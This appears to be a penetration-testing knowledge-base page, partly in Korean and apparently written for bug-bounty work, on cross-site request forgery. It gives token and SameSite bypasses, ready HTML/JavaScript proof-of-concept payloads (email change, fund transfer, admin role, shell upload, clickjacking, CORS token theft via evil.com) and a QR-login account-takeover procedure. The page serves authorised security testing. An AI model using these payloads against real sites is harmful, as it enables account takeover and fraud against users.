# csrf

> **SRC 규율:** 본 문서는 **CSRF 쓰기 성공** 등 여전히 중/고위험도로 인정되는 항목을 테스트합니다(타 사용자 영향/민감한 쓰기 동작이 있을 때만 보고).  
> 문서에 등장하는 CORS는 체인 기반 이해를 위한 것일 뿐이며, CORS를 단독 주 취약점으로 보고하는 것은 **금지**합니다(`cors-vuln-report-priority`: 탐색 금지·작성 금지).

# CSRF — Cross-Site Request Forgery


## 1. CORE CONCEPT

CSRF exploits a victim's active session to perform state-changing requests **from the attacker's origin**.

**Required conditions**:
1. Victim is authenticated (active session cookie)
2. Server identifies session via cookie only (no secondary check)
3. Attacker can predict/construct the valid request
4. Cookie is sent cross-origin (SameSite=None or legacy behavior)

---

## 2. FINDING CSRF TARGETS

**High-value state-changing endpoints**:
```
- Password change         ← account takeover
- Email change            ← account takeover
- Add admin / change role ← privilege escalation
- Bank/payment transfer   ← financial impact
- OAuth app authorization ← hijack oauth flow
- Account deletion
- Two-factor auth disable  
- SSH key / API key addition
- Webhook configuration
- Profile/contact info update
```

---

## 3. TOKEN BYPASS TECHNIQUES

### No Token Present
Simplest case — form simply lacks CSRF token. Check if POST /change-email has any token. If not → trivially exploitable.

### Token Not Validated (most common finding!)
Token exists in request but is never verified server-side:
```
Remove the _csrf_token parameter entirely → does request still succeed?
→ YES → trivial bypass
```

### Token Tied to Session but Not to User
```
Step 1: Log in as UserA → obtain valid CSRF token
Step 2: Log in as UserB in other browser → obtain UserB CSRF token  
Step 3: Use UserB's CSRF token in UserA's session (attacker controls UserB)
→ If server validates token exists but doesn't check if it belongs to the session → bypass
```

### Token in Cookie Only
When server sets CSRF token as cookie and expects it back in a header/form:
```
Set-Cookie: csrf=ATTACKER_CONTROLLED
→ If cookie can be set by subdomain (cookie tossing): set cookie to known value
→ Submit form with known token in header + known token in cookie = bypass
```

### Static or Predictable Token
```
→ Same token across all users/sessions
→ Token = base64(username) or md5(session_id) → reversible
→ Token = timestamp → predictable
```

### Double Submit Cookie Pattern (broken if subdomain trusted)
```
If attacker can write cookies for .target.com from subdomain XSS or cookie tossing:
→ Set csrf_cookie=CONTROLLED on .target.com
→ Submit request with X-CSRF-Token: CONTROLLED
→ Server checks header == cookie → match → bypass
```

---

## 4. SAMESITE BYPASS SCENARIOS

**SameSite=Lax** (modern browser default): cookies sent for top-level GET navigation, NOT for cross-site iframe/form POST.

**Bypass SameSite=Lax via GET method**:
```html
<!-- If server accepts GET for state-changing endpoint: -->
<img src="https://target.com/account/delete?confirm=yes">
<script>document.location = 'https://target.com/transfer?to=attacker&amount=1000';</script>
```

**Bypass via subdomain XSS (SameSite Lax/Strict)**:
```javascript
// XSS on sub.target.com → same-site origin → SameSite cookies sent!
// Use XSS as staging point for CSRF
window.location = 'https://target.com/account/modify?evil=true';
```

**SameSite=None** (legacy or explicit): cookies sent everywhere → classic CSRF applies.

**Cookie issued recently? Lax exemption:**
Chrome has a 2-minute exception where Lax cookies ARE sent on cross-site POSTs if the cookie was just set (for OAuth flows). Race window: set cookie, immediately trigger CSRF within 2 minutes.

---

## 5. CSRF PROOF OF CONCEPT TEMPLATES

### Simple Form POST
```html
<html>
<body>
<form id="csrf" action="https://target.com/account/email/change" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com">
  <input type="hidden" name="confirm_email" value="attacker@evil.com">
</form>
<script>document.getElementById('csrf').submit();</script>
</body>
</html>
```

### Auto-click Submit
```html
<body onload="document.forms[0].submit()">
<form action="https://target.com/transfer" method="POST">
  <input name="to" value="attacker_account">
  <input name="amount" value="10000">
</form>
</body>
```

### CSRF via GET (with img tag)
```html
<img src="https://target.com/api/v1/admin/delete-user?id=12345" style="display:none">
```

### CSRF with Custom Header (XMLHttpRequest — same-origin only, defeats naive defenses)
If API requires custom header like `X-CSRF-Token` but also accepts JSON with wildcard CORS — custom headers don't protect if CORS misconfigured:
```javascript
// If Access-Control-Allow-Origin: * with credentials → broken
var xhr = new XMLHttpRequest();
xhr.open("POST", "https://target.com/api/transfer");
xhr.setRequestHeader("Content-Type", "application/json");
xhr.withCredentials = true;  // still need cookie sending
xhr.send('{"to":"attacker","amount":1000}');
```

---

## 6. JSON CSRF

When endpoint accepts `Content-Type: application/json` — fetch() with CORS credentials:

```javascript
// If CORS allows credentials + the endpoint:
fetch('https://target.com/api/v1/change-email', {
  method: 'POST',
  credentials: 'include',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({email: 'attacker@evil.com'})
});
```
**Requires**: `Access-Control-Allow-Origin: https://attacker.com` AND `Access-Control-Allow-Credentials: true`

**If server only accepts `application/json` but no fetch CORS:**
Can't do proper JSON CSRF from HTML form (forms can only send `application/x-www-form-urlencoded`, `multipart/form-data`, `text/plain`).

**Trick — Content-Type Downgrade**: If server processes `text/plain` body as JSON:
```html
<form enctype="text/plain" method="POST" action="https://target.com/api">
  <input name='{"email":"attacker@evil.com","ignore":"' value='"}'>
</form>
```
Resulting body: `{"email":"attacker@evil.com","ignore":"="}`

---

## 7. MULTIPART CSRF

When changing `Content-Type` from `application/json` to `multipart/form-data` and request still works:
```html
<form method="POST" action="https://target.com/api/update" enctype="multipart/form-data">
  <input name="email" value="attacker@evil.com">
</form>
```

---

## 8. CSRF + XSS COMBINATION (CSRF Token Bypass)

When CSRF protection is otherwise solid, XSS enables CSRF bypass:
```javascript
// Step 1: XSS reads CSRF token from DOM
var token = document.querySelector('input[name="csrf_token"]').value;
// Step 2: Submit CSRF request with real token
var xhr = new XMLHttpRequest();
xhr.open('POST', '/account/delete', true);
xhr.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
xhr.send('confirm=yes&csrf_token=' + token);
```

---

## 9. OAUTH CSRF (STATE PARAMETER MISSING)

OAuth flow without `state` parameter → CSRF on the OAuth authorization:

**Attack**:
1. Attacker initiates OAuth flow, gets authorization code
2. Before exchanging code, stops the flow (captures the redirect URL with code)
3. Sends victim the crafted URL: `https://target.com/oauth/callback?code=ATTACKER_CODE`
4. Victim's browser exchanges the attacker's code → victim's account linked to attacker's OAuth provider

**Impact**: Attacker can log in as victim.

---

## 10. CSRF TESTING CHECKLIST

```
□ Remove CSRF token entirely → does request succeed?
□ Change CSRF token to random value → does request succeed?
□ Use CSRF token from another user's session → does request succeed?
□ Check if GET version of POST endpoint exists
□ Check SameSite attribute of session cookie
□ Test if Content-Type change (json → form → text/plain) still processes
□ JSON CSRF: "크로스 사이트 쓰기 작업 성공 여부"를 증거로 삼으며, CORS 단독 보고서는 제출하지 말 것(SRC에서 CORS 탐색/작성 금지)
□ Check OAuth flows for missing state parameter
□ QR / 스캔 로그인: token이 URL에 들어갈 수 있는지, 로그인 상태에서 해당 URL을 열면 확인 처리되는지 점검(§18)
□ Test referrer-based protection: send request with no Referer header
□ Test referrer-based protection: spoof subdomain in referer
```

---

## 11. JSON CSRF TECHNIQUES

### Method 1: text/plain Disguise

```html
<!-- Browser sends Content-Type: text/plain with JSON-like body -->
<form action="https://target.com/api/role" method="POST" enctype="text/plain">
  <input name='{"role":"admin","ignore":"' value='"}' type="hidden">
  <input type="submit" value="Click me">
</form>
<!-- Resulting body: {"role":"admin","ignore":"="} -->
<!-- Server may parse as JSON if it doesn't strictly check Content-Type -->
```

### Method 2: XHR with Credentials

```html
<script>
var xhr = new XMLHttpRequest();
xhr.open("POST", "https://target.com/api/role", true);
xhr.withCredentials = true;
xhr.setRequestHeader("Content-Type", "application/json");
xhr.send('{"role":"admin"}');
</script>
<!-- Only works if CORS allows the origin (misconfigured CORS + CSRF combo) -->
```

### Method 3: fetch() API

```html
<script>
fetch("https://target.com/api/role", {
  method: "POST",
  credentials: "include",
  headers: {"Content-Type": "text/plain"},
  body: '{"role":"admin"}'
});
</script>
```

---

## 12. MULTIPART CSRF & CLIENT-SIDE PATH TRAVERSAL

### Multipart File Upload CSRF

```html
<script>
var formData = new FormData();
formData.append("file", new Blob(["malicious content"], {type: "text/plain"}), "shell.php");
formData.append("action", "upload");

fetch("https://target.com/upload", {
  method: "POST",
  credentials: "include",
  body: formData
});
</script>
```

### Client-Side Path Traversal to CSRF (CSPT2CSRF)

```
Normal flow: Frontend fetches /api/user/PROFILE_ID/settings
Attack: Set PROFILE_ID to ../../admin/dangerous-action

Result: Frontend's fetch() hits /api/admin/dangerous-action with victim's cookies
This converts a path traversal into a CSRF-like attack without needing a CSRF token
```

| Aspect | Traditional CSRF | CSPT2CSRF |
|---|---|---|
| Origin | Attacker's site | Same-origin JavaScript |
| Token bypass | Needs token forgery | No token needed (same-origin) |
| SameSite | Blocked by SameSite=Strict | Bypasses SameSite (same site!) |
| Detection | Standard CSRF checks | Requires input validation on path segments |

---

## 13. SAMESITE=LAX ADVANCED BYPASS TECHNIQUES

### 13.1 Top-level navigation via `window.open()` (2-minute window)

Chrome's Lax+POST exception: cookies with `SameSite=Lax` are sent on cross-site POST requests if the cookie was set within the last 2 minutes (exists for OAuth flows).

```javascript
// Attacker page: trigger login to set a fresh cookie, then immediately CSRF
// Step 1: Force victim to visit target (sets fresh session cookie)
window.open('https://target.com/login');
// Step 2: Within 2 minutes, POST to state-changing endpoint
setTimeout(() => {
    const form = document.createElement('form');
    form.method = 'POST';
    form.action = 'https://target.com/account/change-email';
    form.innerHTML = '<input name="email" value="attacker@evil.com">';
    document.body.appendChild(form);
    form.submit();
}, 5000);
```

### 13.2 302 redirect chain from attacker site

Lax cookies are sent on top-level GET navigations. A redirect chain converts GET into action:

```text
1. Attacker page → 302 redirect to https://target.com/transfer?to=attacker&amount=1000
2. Browser follows redirect as top-level navigation → Lax cookies sent
3. If target accepts GET for state-changing operations → CSRF succeeds
```

### 13.3 Method override: POST disguised as GET

Many frameworks support method override via `_method` parameter:

```text
GET /account/delete?_method=DELETE&confirm=yes HTTP/1.1
GET /transfer?_method=POST&to=attacker&amount=1000 HTTP/1.1
```

Headers that trigger method override:
```text
X-HTTP-Method-Override: POST
X-Method-Override: DELETE
_method=PUT (Rails, Laravel, Symfony)
```

SameSite=Lax allows the GET → framework processes it as POST/DELETE via override → CSRF on "POST-only" endpoints.

---

## 14. ADVANCED JSON CSRF TECHNIQUES

### 14.1 Flash-based Content-Type manipulation (legacy)

Flash (pre-2021) could send arbitrary `Content-Type` headers cross-origin without preflight:

```actionscript
var req:URLRequest = new URLRequest("https://target.com/api/role");
req.method = "POST";
req.contentType = "application/json";
req.data = '{"role":"admin"}';
navigateToURL(req);
```

Legacy but still relevant for older internal applications.

### 14.2 fetch() no-cors mode limitations and workarounds

`fetch()` in `no-cors` mode can send simple requests but cannot set `Content-Type: application/json` (triggers preflight) or read the response.

Workaround — if the server accepts `text/plain` body and parses it as JSON:

```javascript
fetch('https://target.com/api/role', {
    method: 'POST',
    mode: 'no-cors',
    credentials: 'include',
    headers: {'Content-Type': 'text/plain'},
    body: '{"role":"admin"}'
});
```

### 14.3 Encoding JSON as form-urlencoded

Some backends accept both content types:

```html
<form action="https://target.com/api/role" method="POST">
  <input name="role" value="admin">
  <input name="user_id" value="123">
</form>
```

If the server processes `role=admin&user_id=123` the same as `{"role":"admin","user_id":123}` → CSRF via plain HTML form without CORS preflight.

---

## 15. CSRF + CORS MISCONFIGURATION CHAINS

> **SRC:** 본 절은 "token 읽기 → 이후 CSRF 쓰기" 흐름을 이해하기 위한 참고용입니다.  
> 주 취약점은 **CSRF / 권한 없는 쓰기**로 작성하며, CORS 보고서를 별도로 제출하지 **마세요**.

### Reflected Origin + Credentials

```text
1. Target API reflects Origin in Access-Control-Allow-Origin
2. Access-Control-Allow-Credentials: true
3. Attacker page sends credentialed fetch() from https://evil.com
4. Response is readable → CSRF token extracted from response
5. Second request with valid CSRF token → bypass all CSRF defenses
```

```javascript
fetch('https://target.com/api/profile', {credentials: 'include'})
  .then(r => r.json())
  .then(data => {
      fetch('https://target.com/api/change-email', {
          method: 'POST',
          credentials: 'include',
          headers: {
              'Content-Type': 'application/json',
              'X-CSRF-Token': data.csrf_token
          },
          body: JSON.stringify({email: 'attacker@evil.com'})
      });
  });
```

### Subdomain XSS → CORS → CSRF

If `*.target.com` is in the CORS allowlist and an XSS exists on any subdomain:
1. Exploit XSS on `blog.target.com`
2. From XSS context, fetch API at `api.target.com` (CORS allows subdomain)
3. Read CSRF token from response
4. Submit state-changing request with valid token

---

## 16. CSRF TOKEN FIXATION (PRE-SESSION TOKENS)

If CSRF tokens are issued before authentication and remain valid after login:

```text
1. Attacker visits target.com → receives CSRF token T1
2. Attacker forces victim's browser to use T1:
   a. Cookie tossing from subdomain
   b. CRLF injection to set csrf_cookie
3. Victim logs in — CSRF token unchanged
4. Attacker submits CSRF request with known T1 → succeeds
```

### Test procedure

```text
□ Obtain CSRF token as unauthenticated user
□ Log in — does the CSRF token change?
□ If unchanged → token fixation: pre-auth token works post-auth
□ Use pre-auth token in a CSRF PoC against authenticated endpoint
```

---

## 17. CLICKJACKING AS CSRF BYPASS

When CSRF protections are solid but `X-Frame-Options` / `frame-ancestors` is missing:

### Attack flow

```text
1. Target page is frameable (no X-Frame-Options / CSP frame-ancestors)
2. Attacker creates transparent iframe overlay
3. Victim sees attacker content, clicks land on target's action button in hidden iframe
4. Click originates from same origin (within iframe) — bypasses CSRF tokens
```

### PoC template

```html
<html>
<body>
<div style="position:relative">
  <iframe src="https://target.com/account/settings"
    style="opacity:0.0001; position:absolute; top:0; left:0;
           width:500px; height:500px; z-index:2;">
  </iframe>
  <button style="position:absolute; top:250px; left:200px; z-index:1;
                 padding:20px; font-size:24px;">
    Click to claim prize!
  </button>
</div>
</body>
</html>
```

### Defense check

```text
□ X-Frame-Options: DENY or SAMEORIGIN header present?
□ CSP: frame-ancestors 'self' or frame-ancestors 'none'?
□ If neither → clickjacking possible → CSRF bypass via iframe
```

---

## 18. QR 스캔 로그인 CSRF → 계정 탈취 (단축표 포인터 있음)

> 핵심 원리: 이미 로그인된 사용자가 유도된 URL을 열면 Cookie가 자동으로 전송되어 공격자 대신 "스캔 확인"을 누른 것과 동일한 효과가 발생합니다.  
> 비밀번호 변경/송금 CSRF와 같은 유형이며 "스캔 확인" 단계를 노립니다. 단축표의 한 줄 항목이 본 절을 가리킵니다.  
> 지식 베이스에 기록하는 것은 기법이며, 특정 사이트의 실제 token 값이 아닙니다.

### 18.1 식별 대상 (초반 진입 시 바로 식별 가능)

아래 조건이 동시에 보이면 초반 점검 항목으로 진행합니다:

- 로그인 페이지에 QR 코드 / "앱으로 스캔" 기능이 있음
- 비로그인 상태에서 생성 API를 호출하면 응답에 `token`(또는 ticket / scene / sid)이 포함되며, 보통 만료 시간이 함께 제공됨
- 동일 사이트에 쿼리 파라미터를 받는 로그인 URL이 존재함: `/login?token=`, `?ticket=`, `agentType=` 등

### 18.2 체인 검증 절차 (양쪽 브라우저 사용)

```
공격자 (시크릿 모드, 비로그인)
  → QR 스캔 로그인 열기
  → token 생성 요청/응답 캡처 (주요 path: qrcode / qr / gen_login_token / is_token_login 포함)
  → 획득한 token을 로그인 페이지 URL에 삽입

피해자 (동일 사이트에 이미 로그인된 상태)
  → 해당 URL 열기 (최상위 내비게이션 이동만으로 충분하며, SameSite=Lax 최상위 GET과 부합)
  → 서버가 해당 token을 피해자 계정에 바인딩 (스캔 확인과 동일)

공격자 시크릿 창
  → 폴링/새로고침 후 피해자 계정으로 로그인됨
```

URL 구성 형태 (필드명은 현장 환경에 맞게 수정하며 그대로 복사하지 않음):

```
https://대상로그인페이지?token=방금획득한token
https://대상로그인페이지?agentType=숫자&token=...&lang=...
```

### 18.3 성공 기준

공격자의 **비로그인** 측 화면에 상대방의 프로필/계정이 표시되고 상대방 계정으로 기능을 사용할 수 있어야 합니다.  
단순히 "로그인된 사용자가 링크를 열었다"는 사실만으로는 부족하며, 시크릿 창 쪽으로 로그인 세션이 이전되어야 합니다.

### 18.4 오탐/실패 케이스 (취약점이 아닌 형태이며, 이 사이트에서 안 통했다고 기법 자체를 폐기하지 않음)

- token 만료 후 클릭 시 양쪽 모두 로그인되지 않음
- 링크를 열었을 때 새 QR 코드만 다시 표시하고 현재 로그인 계정에 token을 바인딩하지 않음
- 반드시 모바일 앱으로 실제 스캔해야 하며, URL 열기만으로는 확인 처리되지 않음

이 사이트에서 401이 반환되거나 token이 교체되어 실패했더라도 이 사이트에만 해당하지 않을 뿐이므로, **다음 유사 사이트에서도 동일하게 점검**하며 단축표에서 이 항목을 삭제하지 않습니다.

### 18.5 유사 기법과의 구분

| 본 항목 | 혼동하지 말 것 |
|---------|----------------|
| 스캔 확인 단계의 CSRF | 비로그인 상태에서 비즈니스 API 직접 조회 |
| 피해자가 이미 로그인된 상태여야 함(세션 필요) | 무비밀번호 로그인 우회, 빈 비밀번호로 관리자 접속 |
| GET 로그인 URL만으로 확인 가능 | POST + 커스텀 헤더가 필수인 상태 변경 CSRF(그 유형은 별도 테스트 필요) |

OAuth에서 `state` 누락으로 code를 피해자에게 전달하는 기법(§9)과 유사합니다. 둘 다 "이미 로그인된 사용자가 공격자가 준비한 콜백을 여는" 구조이지만, QR 스캔 항목은 authorization code가 아니라 **QR token**을 대상으로 합니다.

### 18.6 초반 프로브 (진입점이 있으면 30초 내 점검)

1. 비로그인 상태에서 QR 스캔 로그인을 열고 token 생성 API를 캡처합니다.  
2. 응답에 token / 만료 필드가 있는지, 프론트엔드가 `/login?token=` 형태를 조합하는지 확인합니다.  
3. 본인이 이미 로그인해 둔 다른 브라우저 프로필로 조합한 URL을 엽니다.  
4. 비로그인 브라우저로 돌아가 본인 계정으로 로그인되었는지 확인합니다.  

4단계가 성립하면 `src-value` 기준에 따라 계정 탈취 보고서를 작성합니다. 실제 키/token 값은 보고서에만 기록하고 단축표에는 적지 않습니다.

### 18.7 소셜 앱 내장 브라우저 (발견 시에만 점검)

페이지가 소셜 앱 WebView에서 열리고 도메인별로 `pskey` / 무음 OAuth가 자동 포함되는 경우, 동일 도메인 XSS로 인증 정보를 추출하거나 로그인된 사용자 대신 스캔 확인을 수행할 수 있습니다. **모든 사이트의 필수 점검 항목은 아니며**, 이러한 래퍼가 없다면 위의 QR 스캔 CSRF만 점검합니다. 단축표에는 추가하지 않습니다.
